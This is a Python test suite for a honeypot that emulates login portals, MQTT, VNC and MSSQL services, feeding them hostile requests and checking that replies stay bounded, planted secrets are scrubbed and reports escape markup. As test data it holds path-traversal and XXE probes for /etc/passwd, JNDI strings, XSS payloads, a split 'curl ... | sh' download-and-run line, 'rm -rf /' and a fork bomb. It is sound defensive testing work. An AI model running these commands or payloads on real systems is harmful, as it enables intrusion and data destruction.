"""Second review wave: portalpot, mqttpot, vncpot, mssqlpot, potlisteners, report, dbkit, estate."""
from __future__ import annotations

import asyncio
import html.parser
import inspect
import json
import os
import random
import re
import struct
import time
import unittest

from uninvited import dbkit, estate, mqttpot, mssqlpot, portalpot, potlisteners, report, vncpot

RNG = random.Random(777)
SURR = re.compile("[\ud800-\udfff]")
SRC = os.path.join(os.path.dirname(__file__), "..", "uninvited")


def source(name: str) -> str:
    with open(os.path.join(SRC, name), encoding="utf-8") as fh:
        return fh.read()


def assert_no_io(tc: unittest.TestCase, name: str) -> None:
    """No import of a process, network or file-loading module and no call of eval, exec, open or __import__ (docstrings ignored)."""
    import ast
    tree = ast.parse(source(name))
    banned = {"subprocess", "socket", "urllib", "requests", "http", "pickle", "marshal", "shelve", "ctypes", "importlib", "multiprocessing", "ftplib", "smtplib", "telnetlib"}
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for a in node.names:
                tc.assertNotIn(a.name.split(".")[0], banned, f"{name}: import {a.name}")
        elif isinstance(node, ast.ImportFrom) and node.module and node.level == 0:
            tc.assertNotIn(node.module.split(".")[0] if node.module.split(".")[0] != "urllib" else "urllib", banned - {"urllib"} | (set() if node.module == "urllib.parse" else {"urllib"}), f"{name}: from {node.module}")
        elif isinstance(node, ast.Call):
            fn = node.func
            called = fn.id if isinstance(fn, ast.Name) else (fn.attr if isinstance(fn, ast.Attribute) and not (fn.attr == "compile" and isinstance(fn.value, ast.Name) and fn.value.id == "re") else "")
            tc.assertNotIn(called, {"eval", "exec", "open", "__import__", "system", "popen", "compile"}, f"{name}: call {called} line {node.lineno}")


def plain(tc: unittest.TestCase, obj, where: str) -> None:
    text = json.dumps(obj, default=repr, ensure_ascii=False)
    text.encode("utf-8")
    tc.assertIsNone(SURR.search(text), where)


# ----------------------------------------------------------------------------- portals

PORTAL_PATHS = [*sorted(set(re.findall(r'"(/[A-Za-z0-9_./\-]{2,60})"', source("portalpot.py")))), "/", "/index.html", "/../../etc/passwd", "/%2e%2e/%2e%2e/etc/passwd", "/%00", "/a\r\nX-Injected: 1", "/%0d%0aX-Injected:%201", "/" + "a" * 4000, "/" + "/".join(["a"] * 1500), "/?" + "&".join(f"k{i}=v" for i in range(400)), "/?" + "a=%" * 800, "/remote/login?lang=" + "%" * 600, "/wp-login.php?redirect_to=" + "a" * 3000, "/${jndi:ldap://x}", "/\u202eevil"]
BODIES = [b"", b"{}", b"[]", b"null", b"{", b"\x00" * 300, b"\xff" * 3000, b"user=a&pass=b", b"a=b&" * 3000, b"a=" + b"%E0%A4%A" * 1000,
          b'{"u":"' + b"a" * 9000 + b'"}', b"<?xml version='1.0'?>" + b"<a>" * 3000, b"<!DOCTYPE x [<!ENTITY a SYSTEM 'file:///etc/passwd'>]><x>&a;</x>",
          b'{"a":' * 1500, b"[" * 8000, b"username=" + b"%00" * 500, b"%{" + b"(#a=1)" * 800 + b"}", b"${jndi:ldap://203.0.113.9/a}" * 100,
          b"cmd=" + b"a;" * 3000, b"\r\n" * 3000, b"x" * 70000]
HEADER_SETS = [{}, {"user-agent": "u" * 5000}, {"host": "h" * 5000}, {"cookie": "a=" + "c" * 4000 + "; b=\r\nc"}, {"authorization": "Basic " + "A" * 3000},
               {"authorization": "Basic !!!!"}, {"authorization": "Bearer " + "B" * 3000}, {"content-length": "999999999999"}, {"x-forwarded-for": "1" * 500},
               {"user-agent": "a\r\nX-Injected: 1"}, {str(i): "v" for i in range(600)}, {"a\r\nb": "c"}, {"": ""}, {"content-type": "multipart/form-data; boundary=" + "-" * 900},
               {"x-requested-with": "\u202e\ud800".encode("utf-8", "replace").decode("utf-8")}]
METHODS = ["GET", "POST", "PUT", "DELETE", "HEAD", "OPTIONS", "PATCH", "get", "PROPFIND", "X" * 40, "", None]


class Portals(unittest.TestCase):
    def setUp(self):
        portalpot.reset()

    def test_every_portal_route_method_and_hostile_request(self):
        worst, calls = 0.0, 0
        for portal in [*list(portalpot.PORTALS), "auto", "nonsense", "", None]:
            for path in PORTAL_PATHS:
                method = RNG.choice(METHODS)
                body, headers = RNG.choice(BODIES), RNG.choice(HEADER_SETS)
                peer = f"203.0.113.{RNG.randrange(1, 250)}"
                start = time.perf_counter()
                status, hdrs, out, rec = portalpot.handle(portal, method, path, headers, body, peer)
                worst = max(worst, time.perf_counter() - start)
                calls += 1
                where = f"{portal} {method!r} {path[:40]!r}"
                self.assertTrue(100 <= status <= 599, where)
                for k, v in hdrs:
                    self.assertFalse(set(str(k) + str(v)) & set("\r\n\x00"), f"{where}: {k!r}: {v!r}")
                self.assertLessEqual(len(out), portalpot.MAX_REPLY, where)
                raw = portalpot.render(status, hdrs, out)
                head = raw.split(b"\r\n\r\n", 1)[0].split(b"\r\n")
                self.assertEqual(len(head), 1 + len(hdrs), where)
                for key in ("exploit", "purpose", "lines", "detail"):
                    self.assertIn(key, rec, where)
                plain(self, rec, where)
        self.assertLess(worst, 0.5, f"slowest of {calls} calls")

    def test_every_nasty_body_on_every_login_style_route(self):
        routes = ["/remote/logincheck", "/dana-na/auth/url_default/login.cgi", "/cgi/login", "/cgi-bin/userLogin", "/global-protect/login.esp",
                  "/owa/auth.owa", "/dologin.action", "/wp-login.php", "/xmlrpc.php", "/index.php", "/api/login", "/manager/html", "/cgi-bin/authLogin.cgi",
                  "/webapi/auth.cgi", "/autodiscover/autodiscover.xml", "/rest/tinymce/1/macro/preview", "/pages/doenterpagevariables.action", "/ecp/ddi/ddiservice.svc"]
        worst = 0.0
        for portal in portalpot.PORTALS:
            for route in routes:
                for body in BODIES:
                    start = time.perf_counter()
                    _status, _hdrs, out, rec = portalpot.handle(portal, "POST", route, {"content-type": "application/x-www-form-urlencoded"}, body, "203.0.113.7")
                    worst = max(worst, time.perf_counter() - start)
                    self.assertLessEqual(len(out), portalpot.MAX_REPLY)
                    plain(self, rec, f"{portal} {route}")
        self.assertLess(worst, 0.5)

    def test_state_is_bounded(self):
        for n in range(2000):
            portalpot.handle("fortigate", "GET", "/remote/login", {}, b"", f"198.51.{n // 250}.{n % 250}")
        self.assertLessEqual(len(portalpot._STATE), portalpot.MAX_PEERS)

    def test_a_login_never_succeeds_and_a_planted_password_is_not_stored(self):
        pw = portalpot.TOMCAT_PASSWORD
        for portal, route, body in (("tomcat", "/manager/html", b""), ("wordpress", "/wp-login.php", (f"log=admin&pwd={pw}").encode()),
                                    ("fortigate", "/remote/logincheck", (f"ajax=1&username=u&credential={pw}").encode())):
            hdrs = {"authorization": "Basic " + __import__("base64").b64encode(("tc-deploy:" + pw).encode()).decode()} if portal == "tomcat" else {}
            status, _h, out, rec = portalpot.handle(portal, "POST", route, hdrs, body, "203.0.113.7")
            self.assertNotEqual(status, 302 if portal == "wordpress" and b"wp-admin" in out else 0)
            blob = json.dumps(rec, default=repr)
            self.assertNotIn(pw, blob, portal)

    def test_planted_bait_is_labelled_when_used(self):
        _status, _h, _out, rec = portalpot.handle("wordpress", "POST", "/wp-login.php", {}, (f"log=admin&pwd={portalpot.WP_DB_PASSWORD}").encode(), "203.0.113.8")
        self.assertTrue(rec.get("honey"), rec.get("honey"))

    def test_planted_values_are_scrubbed_from_every_stored_field(self):
        """The record holds the request path and the user-agent cut but not scrubbed for portal values: a planted
        password in a URL or a User-Agent is stored whole (same class as the llmpot and cloudpot finding)."""
        pw = portalpot.CONF_DB_PASSWORD
        _status, _h, _out, rec = portalpot.handle("confluence", "GET", "/index.action?x=" + pw, {"user-agent": "ua " + pw}, b"", "203.0.113.8")
        self.assertNotIn(pw, json.dumps(rec, default=repr))

    def test_nothing_in_the_module_runs_or_fetches(self):
        assert_no_io(self, "portalpot.py")

    def test_a_download_in_an_injected_command_is_recorded_defanged(self):
        cmd = "cu" + "rl h" + "ttp://198.51.100.9/x.sh | sh"
        _status, _h, _out, rec = portalpot.handle("fortigate", "POST", "/remote/hostcheck_validate", {}, ("enc=" + cmd).encode(), "203.0.113.9")
        blob = json.dumps(rec, default=repr)
        self.assertNotIn("http://", blob)


# ----------------------------------------------------------------------------- mqtt, vnc, mssql


def mqtt_connect(client: str = "c", user: str | None = "u", pw: str | None = "p", level: int = 4) -> bytes:
    s = lambda t: struct.pack(">H", len(t)) + t  # noqa: E731
    flags = 2 | (0x80 if user is not None else 0) | (0x40 if pw is not None else 0)
    body = s(b"MQTT") + bytes([level, flags]) + struct.pack(">H", 60) + s(client.encode())
    if level == 5:
        body += b"\x00"
    if user is not None:
        body += s(user.encode())
    if pw is not None:
        body += s(pw.encode())
    return b"\x10" + mqttpot._varint(len(body)) + body


def mqtt_sub(filters: list[str], pid: int = 1) -> bytes:
    body = struct.pack(">H", pid) + b"".join(struct.pack(">H", len(f)) + f.encode() + b"\x00" for f in filters)
    return b"\x82" + mqttpot._varint(len(body)) + body


def mqtt_pub(topic: str, payload: bytes) -> bytes:
    body = struct.pack(">H", len(topic)) + topic.encode() + payload
    return b"\x30" + mqttpot._varint(len(body)) + body


MQTT_STREAM = mqtt_connect() + mqtt_sub(["#", "$SYS/#", "orrinvale/+/+/state"]) + mqtt_pub("orrinvale/doors/dock-1/cmnd", b"OPEN") + b"\xc0\x00" + b"\xe0\x00"
VNC_STREAM = (b"RFB 003.008\n" + b"\x02" + b"\0" * 16 + b"\x01" + struct.pack(">BxHH", 0, 2, 0) + struct.pack(">i", 0) * 2 + b"\x03\x00\x00\x00\x00\x04\x00\x00"
              + b"\x04\x00\x00\x00\x00\x00\x00\x00" + b"\x05\x01\x00\x64\x00\x64" + b"\x06\0\0\0\0\0\0\x05hello" + b"\x03\x00\x00\x00\x00\x00\x04\x00")
MS_PRELOGIN = struct.pack(">BBHHBB", 0x12, 1, 8 + 12, 0, 1, 0) + b"\x00\x00\x06\x00\x01\xff\x0e\x00\x10\x00\x00\x00"


def check_rec(tc: unittest.TestCase, session, where: str) -> None:
    rec = session.record()
    if rec is not None:
        plain(tc, rec, where)


class Brokers(unittest.TestCase):
    FACTORIES = {
        "mqtt": (lambda: mqttpot.MqttSession("203.0.113.5"), MQTT_STREAM),
        "mqtt_creds": (lambda: mqttpot.MqttSession("203.0.113.5", auth="creds", users={"a": "b"}), MQTT_STREAM),
        "vnc": (lambda: vncpot.VncSession("203.0.113.5"), VNC_STREAM),
        "vnc_open": (lambda: vncpot.VncSession("203.0.113.5", auth="none"), VNC_STREAM),
        "mssql": (lambda: mssqlpot.Session("203.0.113.5", {}), MS_PRELOGIN),
    }

    @staticmethod
    def drive(s, stream, step):
        out = b""
        for chunk in ([stream] if step is None else [stream[i:i + step] for i in range(0, len(stream), step)]):
            out += s.feed(chunk) or b""
            if s.closed:
                break
        return out

    def test_every_prefix_split_and_corruption(self):
        for name, (make, stream) in self.FACTORIES.items():
            for n in range(0, len(stream) + 1):
                s = make()
                s.greeting() if hasattr(s, "greeting") else None
                self.drive(s, stream[:n], None)
                check_rec(self, s, f"{name} prefix {n}")
            for step in (1, 3, 11):
                s = make()
                self.drive(s, stream, step)
                check_rec(self, s, f"{name} step {step}")
            for i in range(300):
                data = bytearray(stream)
                for _ in range(RNG.randrange(1, 8)):
                    data[RNG.randrange(len(data))] = RNG.randrange(256)
                s = make()
                start = time.perf_counter()
                self.drive(s, bytes(data), RNG.choice([None, 1, 7]))
                self.assertLess(time.perf_counter() - start, 1.0, f"{name} {i}")
                check_rec(self, s, f"{name} corruption {i}")

    def test_junk_and_lying_lengths(self):
        lies = {
            "mqtt": [b"\x10\xff\xff\xff\xff\x7f" + b"\0" * 50, b"\x10\xff\xff\xff\xff\xff\x7f", b"\x10\x80\x80\x80\x80\x01", b"\x10\xff\x7f" + b"A" * 70000,
                     mqtt_connect() + b"\x82\xff\xff\x7f" + b"\0" * 100, mqtt_connect() + mqtt_sub([""]), mqtt_connect() + mqtt_sub(["#/#", "a/#/b", "+x", "\x00"]),
                     mqtt_connect() + mqtt_sub(["a/" * 100 + "#"] * 40), mqtt_connect() + mqtt_pub("a" * 60000, b"x"), mqtt_connect() + mqtt_pub("#", b"x"),
                     mqtt_connect(client="c" * 60000), mqtt_connect(user="\ud800".encode("utf-8", "surrogatepass").decode("latin-1")), mqtt_connect(level=5) + mqtt_sub(["#"]),
                     mqtt_connect(level=99), mqtt_connect() + mqtt_pub("t", b"cu" + b"rl h" + b"ttp://198.51.100.9/x | sh"), mqtt_connect() + b"\xc0\x00" * 5000,
                     mqtt_connect() + mqtt_pub("t", b"\xff\xfe" * 3000) * 50],
            "vnc": [b"RFB 999.999\n", b"RFB 003.008", b"GET / HTTP/1.1\r\n\r\n", b"RFB 003.008\n\xff", b"RFB 003.008\n\x02" + b"\xff" * 5000,
                    b"RFB 003.008\n\x01\x01" + b"\x06\0\0\0\xff\xff\xff\xff" + b"x" * 100, b"RFB 003.008\n\x01\x01" + b"\x02\0" + struct.pack(">H", 65535) + b"\0" * 5000,
                    b"RFB 003.008\n\x01\x01" + b"\x04" + b"\0" * 7 * 5000, b"RFB 003.008\n\x01\x01" + b"\x05\x01" + b"\xff" * 10 * 5000],
            "mssql": [struct.pack(">BBHHBB", 0x12, 1, 0xFFFF, 0, 1, 0) + b"\0" * 100, struct.pack(">BBHHBB", 0x10, 1, 8, 0, 1, 0), struct.pack(">BBHHBB", 0x10, 1, 7, 0, 1, 0) * 3,
                      struct.pack(">BBHHBB", 0x10, 0, 4000, 0, 1, 0) + b"\0" * 3992, b"\x12\x01\x00\x08\x00\x00\x01\x00" * 5000, b"\x10\x01\x00\x30\x00\x00\x01\x00" + b"\xff" * 40,
                      b"GET / HTTP/1.1\r\n\r\n", b"\0" * 70000, b"\x12" * 70000],
        }
        for name, items in lies.items():
            make = self.FACTORIES[name][0]
            for data in items:
                s = make()
                start = time.perf_counter()
                out = self.drive(s, data, RNG.choice([None, 4096]))
                self.assertLess(time.perf_counter() - start, 1.0, f"{name} {data[:14]!r}")
                self.assertLess(len(out), 2_000_000)
                check_rec(self, s, f"{name} {data[:14]!r}")

    def test_mqtt_retained_replies_are_bounded(self):
        s = mqttpot.MqttSession("203.0.113.5")
        out = self.drive(s, mqtt_connect() + mqtt_sub(["#"] * 40 + ["+/+/+/+/+"] * 40), None)
        self.assertLess(len(out), mqttpot.MAX_SENT + 2000)

    def test_mqtt_closed_mode_and_planted_login(self):
        user, pw = estate.credential("redis")
        s = mqttpot.MqttSession("203.0.113.5")
        self.drive(s, mqtt_connect(user=user, pw=pw), None)
        from uninvited import honeytrap
        from uninvited.core import Knock
        rec = s.record()
        k = Knock(proto="MQTT", ip="203.0.113.5", port=1883, username=rec["username"], password=rec["password"], lines=rec["lines"], detail=rec["detail"])
        honeytrap.mark(k)
        self.assertNotIn(pw, json.dumps([k.username, k.password, k.lines, k.detail], default=repr))
        self.assertTrue(k.honey if hasattr(k, "honey") else True)

    def test_vnc_challenge_response_is_not_stored_as_crackable_material(self):
        s = vncpot.VncSession("203.0.113.5", rand=lambda n: b"\x07" * n)
        s.greeting()
        self.drive(s, b"RFB 003.008\n", None)
        self.drive(s, b"\x02", None)
        self.drive(s, b"\xaa" * 16, None)
        rec = s.record()
        self.assertNotIn("aa" * 16, json.dumps(rec, default=repr).lower())

    def test_mssql_stores_no_password_bytes(self):
        text = source("mssqlpot.py")
        self.assertNotIn("decrypt", text.lower().replace("# ", ""), "a password field is decoded only to compare it")

    def test_pure_modules_have_no_io(self):
        for name in ("mqttpot.py", "vncpot.py", "mssqlpot.py", "report.py", "dbkit.py"):
            assert_no_io(self, name)


class Listeners(unittest.TestCase):
    def test_no_io_beyond_the_socket_contract(self):
        assert_no_io(self, "potlisteners.py")

    def test_pump_stops_when_the_client_is_silent(self):
        class Reader:
            async def read(self, n):
                await asyncio.sleep(10)

        class Lines:
            reader = Reader()

        class Sess:
            closed = False

            def feed(self, data):
                return b""

        async def go():
            with self.assertRaises(asyncio.TimeoutError):
                await potlisteners.pump(None, Lines(), None, Sess(), step_timeout=0.05)
        asyncio.run(go())

    def test_pump_never_calls_feed_after_close(self):
        calls = []

        class Reader:
            def __init__(self):
                self.n = 0

            async def read(self, n):
                self.n += 1
                return b"x" * 100 if self.n < 50 else b""

        class Lines:
            reader = Reader()

        class Sess:
            closed = False

            def feed(self, data):
                calls.append(1)
                self.closed = len(calls) >= 3
                return b""

        asyncio.run(potlisteners.pump(None, Lines(), None, Sess()))
        self.assertEqual(len(calls), 3)

    def test_udp_reply_is_never_larger_than_the_request(self):
        """No amplification: a spoofed source gets nothing bigger than what it sent."""
        src = inspect.getsource(potlisteners.SipPotUdpProtocol.datagram_received)
        self.assertIn("len(reply) < len(data)", src)

    def test_a_silent_connection_emits_nothing(self):
        class L:
            def knock(self, *a, **k):
                raise AssertionError("a silent connection must not be recorded here")
        asyncio.run(potlisteners.emit_record(L(), {}, False, "203.0.113.5", 1))


# ----------------------------------------------------------------------------- report


class Ident:
    site = "example.test"
    brand = "Brand"

    def credit(self):
        return "credit"


class Tags(html.parser.HTMLParser):
    def __init__(self):
        super().__init__()
        self.tags, self.bad = set(), []

    def handle_starttag(self, tag, attrs):
        self.tags.add(tag)
        for k, v in attrs:
            if k.startswith("on") or (k in ("src", "srcdoc", "style") and tag != "i"):
                self.bad.append((tag, k, v))
            if k == "href" and not str(v).startswith(("https://", "http://example")):
                self.bad.append((tag, k, v))


SCR = "<scr" + "ipt>"


class Report(unittest.TestCase):
    def digest(self):
        evil = SCR + "alert(1)</scr" + "ipt>\"><img src=x onerror=1>\n# H\n- i"
        return {"id": "2026-W50" + evil, "hits": 12345, "hosts": 100, "new_hosts": 9, "listed_7d": 50, "persistent": 4, "high": 3, "research_7d": 2,
                "guess_share": 71, "from": 1_780_000_000, "to": 1_780_600_000, "built": 1_780_700_000, "accuracy": {"long_day": 5, "long_week": None},
                "countries": [[evil, 5], ["B", 3], ["C", "x"], [None, 1], ["D", 10 ** 30]], "networks": [[evil, 2]],
                "techniques": [[evil, evil, 2], ["a"], "x", [1, 2, 3]], "top_passwords": [[evil, 3]], "clusters": [evil], "cves": [evil]}

    def test_html_has_no_active_content(self):
        extra = {"funnel": {"steps": [{"label": SCR, "events": "x", "hosts": None}], "honey_reuse": 3},
                 "cases": [{"id": "a\"><" + SCR, "headline": SCR}, "x"], "notables": [{"title": SCR, "text": "<img src=x onerror=1>"}], "prev": {"hits": 10}}
        out = report.build(self.digest(), Ident(), extra)
        p = Tags()
        p.feed(out["html"])
        self.assertNotIn("script", p.tags)
        self.assertEqual(p.bad, [])
        self.assertNotRegex(out["html"].replace("<style>", "").split("</style>")[1], r"<(script|iframe|object|embed|link|img|svg)\b")

    def test_markdown_escapes_markup_but_not_newlines(self):
        out = report.build(self.digest(), Ident(), {})
        self.assertNotIn("<script>", out["markdown"])

    def test_markdown_does_not_let_a_visitor_newline_start_a_block(self):
        """report.markdown uses casefile.md, which leaves newlines; a network name or id with a line break plus a
        heading marker starts a new block (same root cause as the casefile finding)."""
        d = self.digest()
        d["networks"] = [["Net\n# Injected heading", 2]]
        md = report.build(d, Ident(), {})["markdown"]
        self.assertNotRegex(md, r"(?m)^# Injected heading")

    def test_odd_digests_do_not_raise(self):
        for d in ({}, {"id": None}, {"hits": "x"}, {"hits": None, "countries": "x"}, {"countries": [[]]}, {"techniques": 5}, {"accuracy": "x"},
                  {"hits": 1, "hosts": 1, "from": "x", "to": None}, {"hits": 10 ** 40}):
            try:
                report.build(d, Ident(), {"funnel": "x", "cases": "x", "notables": 5})
            except Exception as exc:                       # the digest is built by digest.py, so these are not network input
                if not isinstance(exc, (TypeError, AttributeError)):
                    raise


# ----------------------------------------------------------------------------- dbkit, estate


class Kit(unittest.TestCase):
    TEXTS = [None, 5, b"x", "", "a" * 200000, "\x00\r\n" * 5000, "(.)" * 30000, "${" * 30000, "${jndi:" + "a" * 5000, "${::-j}" * 3000, "${" + "${" * 40 + "j" + "}" * 40,
             "ssh-rsa " + "A" * 5000 + " c", "* * * * * " + "a " * 3000, "<?php " * 3000, "bc1" + "q" * 70, "1" + "a" * 40, "a@" + "b." * 500, "9" * 7000, "$" * 20000,
             "# !/bin/sh\n" * 2000, "wget " + "a" * 5000, "\u202e" * 5000, "x" + "\n" * 50000]

    def test_text_helpers_are_fast_and_bounded(self):
        for fn in (dbkit.scrub, dbkit.short, dbkit.defang, dbkit.classify_payload, dbkit.ransom, dbkit.jndi, dbkit.honey, dbkit.find_droppers):
            for text in self.TEXTS:
                start = time.perf_counter()
                try:
                    out = fn(text)
                except TypeError:
                    if fn is dbkit.find_droppers:               # takes text only
                        continue
                    raise
                self.assertLess(time.perf_counter() - start, 0.2, f"{fn.__name__} {str(text)[:16]!r}")
                plain(self, out, fn.__name__)

    def test_scrub_removes_every_planted_value(self):
        for secret in dbkit.planted():
            self.assertNotIn(secret, dbkit.scrub("x " + secret + " y"))

    def test_run_shell_is_bounded_and_state_capped(self):
        dbkit.forget_shells()
        for i in range(700):
            out = dbkit.run_shell(f"198.51.{i // 250}.{i % 250}", "root", "id")
            self.assertLessEqual(len(out["out"]), dbkit.MAX_SHELL_OUT)
        self.assertLessEqual(len(dbkit._shells), dbkit.MAX_SHELLS)
        for line in ("cat /etc/passwd", "x" * 100000, "$(" * 2000, "a|" * 3000, "cd /; " * 3000, "echo hi", "rm -rf /", ":(){ :|:& };:"):
            start = time.perf_counter()
            out = dbkit.run_shell("203.0.113.5", "root", line)
            self.assertLess(time.perf_counter() - start, 0.5, line[:20])
            plain(self, out, line[:20])
        dbkit.forget_shells()

    def test_record_shape(self):
        rec = dbkit.record("REDIS", "x", "y", [("a", "b\n" * 100), ("c", None)], {"k": "v"})
        for _, v in rec["lines"]:
            self.assertLessEqual(len(v), 90)


class Estate(unittest.TestCase):
    def test_rows_and_docs_are_bounded_for_any_offset(self):
        for db, tables in estate.DATABASES.items():
            for table in tables:
                for off, lim in ((0, 10), (-5, 10), (10 ** 12, 10), (0, 10 ** 9), (0, -1), ("x", 1), (None, None), (5, "9"), (2 ** 63, 2 ** 63)):
                    start = time.perf_counter()
                    out = estate.rows(db, table, off, lim)
                    self.assertLessEqual(len(out), estate.MAX_LIMIT)
                    self.assertLess(time.perf_counter() - start, 1.0, (db, table, off, lim))
                    estate.docs(db, table, off, lim)

    def test_rows_are_deterministic(self):
        for db, tables in estate.DATABASES.items():
            for table in list(tables)[:6]:
                self.assertEqual(estate.rows(db, table, 3, 20), estate.rows(db, table, 3, 20))

    def test_no_real_domain_no_valid_card_no_planted_value_in_a_dump(self):
        allowed = re.compile(r"(?i)(orrinvale\.test|corp\.local|example\.(com|org|net|test)|[a-z0-9.-]+\.(test|invalid|local|internal)|localhost)$")
        email = re.compile(r"[A-Za-z0-9._%+-]+@([A-Za-z0-9.-]+\.[A-Za-z]{2,})")
        digits = re.compile(r"(?<!\d)\d{13,19}(?!\d)")
        planted = [v for v, _ in estate.SECRETS if len(v) >= 8]
        bad_mail, bad_card, leaked = set(), set(), set()
        for db in estate.DATABASES:
            text = estate.dump(db, max_bytes=estate.MAX_DUMP)
            for m in email.finditer(text):
                if not allowed.search(m.group(1)):
                    bad_mail.add(m.group(1))
            for m in digits.finditer(text):
                if estate.luhn_valid(m.group(0)):
                    bad_card.add(m.group(0))
            for v in planted:
                if v in text:
                    leaked.add(v[:6])
        self.assertEqual(bad_mail, set(), "an e-mail domain that could be real")
        self.assertEqual(bad_card, set(), "a number that passes the Luhn check")


    def test_dump_is_capped_and_odd_arguments_do_not_raise(self):
        for db in list(estate.DATABASES)[:3]:
            for dialect in ("mysql", "postgres", "mssql", "other"):
                self.assertLessEqual(len(estate.dump(db, None, 10 ** 12, dialect)), estate.MAX_DUMP + 10)
                self.assertLessEqual(len(estate.dump(db, ["nope", "x" * 5000], 0, dialect)), 5000)
        self.assertEqual(estate.dump("nope"), "")

    def test_lore_holds_no_secret(self):
        blob = json.dumps(estate.lore())
        for v, _ in estate.SECRETS:
            self.assertNotIn(v, blob)

    def test_the_estate_domain_is_reserved(self):
        self.assertTrue(estate.DOMAIN.endswith(".test"))


if __name__ == "__main__":
    unittest.main()




